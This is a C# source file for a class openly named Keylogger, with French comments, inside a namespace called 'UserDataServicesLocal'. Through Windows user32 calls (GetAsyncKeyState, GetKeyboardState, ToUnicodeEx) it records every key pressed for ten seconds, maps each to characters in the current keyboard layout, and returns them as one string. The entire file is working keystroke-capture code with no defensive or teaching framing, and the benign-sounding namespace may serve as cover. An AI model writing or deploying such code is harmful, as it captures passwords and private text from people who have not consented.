using System.Runtime.InteropServices;
using System.Text;

namespace UserDataServicesLocal
{
    public class Keylogger
    {
        #region Variables
        [DllImport("user32.dll")]
        public static extern int GetKeyboardState(byte[] lpKeyState);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        public static extern int ToUnicodeEx(
            uint wVirtKey,
            uint wScanCode,
            byte[] lpKeyState,
            [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder pwszBuff,
            int cchBuff,
            uint wFlags,
            IntPtr dwhkl);

        [DllImport("user32.dll")]
        public static extern IntPtr GetKeyboardLayout(uint idThread);

        [DllImport("user32.dll")]
        public static extern short GetAsyncKeyState(int vKey);
        #endregion

        public List<string> GetKeyloggerDataList()
        {
            Console.WriteLine("Démarrage du keylogger...");

            // Liste pour stocker les touches pressées
            List<string> loggedKeys = new List<string>();

            // Démarre le keylogger
            DateTime startTime = DateTime.Now;
            while ((DateTime.Now - startTime).TotalSeconds < 10) // Durée de 10 secondes
            {
                Thread.Sleep(10); // Réduit la charge CPU

                for (int vKey = 8; vKey <= 255; vKey++)
                {
                    if (GetAsyncKeyState(vKey) == -32767) // Touche pressée
                    {
                        string key = GetKeyPressed(vKey);

                        if (!string.IsNullOrEmpty(key))
                        {
                            loggedKeys.Add(key); // Ajoute la touche à la liste
                        }
                    }
                }
            }

            return new List<string> { string.Join("", loggedKeys) };
        }

        static string GetKeyPressed(int vKey)
        {
            byte[] keyboardState = new byte[256];
            GetKeyboardState(keyboardState);

            var buffer = new StringBuilder(2); // Max length for ToUnicodeEx output
            IntPtr keyboardLayout = GetKeyboardLayout(0); // Détecte le layout clavier actuel

            int result = ToUnicodeEx((uint)vKey, 0, keyboardState, buffer, buffer.Capacity, 0, keyboardLayout);

            if (result > 0)
            {
                return buffer.ToString(); // Caractère final après prise en compte du layout
            }

            // Gestion des cas spéciaux (Backspace, Enter, etc.)
            switch (vKey)
            {
                case 8: // Backspace
                    return "[Backspace]";
                case 13: // Enter
                    return "\n";
                case 32: // Space
                    return " ";
                case 160: // Left Shift
                case 161: // Right Shift
                case 162: // Left Ctrl
                case 163: // Right Ctrl
                case 164: // Left Alt
                case 165: // Right Alt (Alt Gr)
                    return ""; // Ignore les touches de modification
                default:
                    return ""; // Ignore les autres touches non reconnues
            }
        }
    }
}
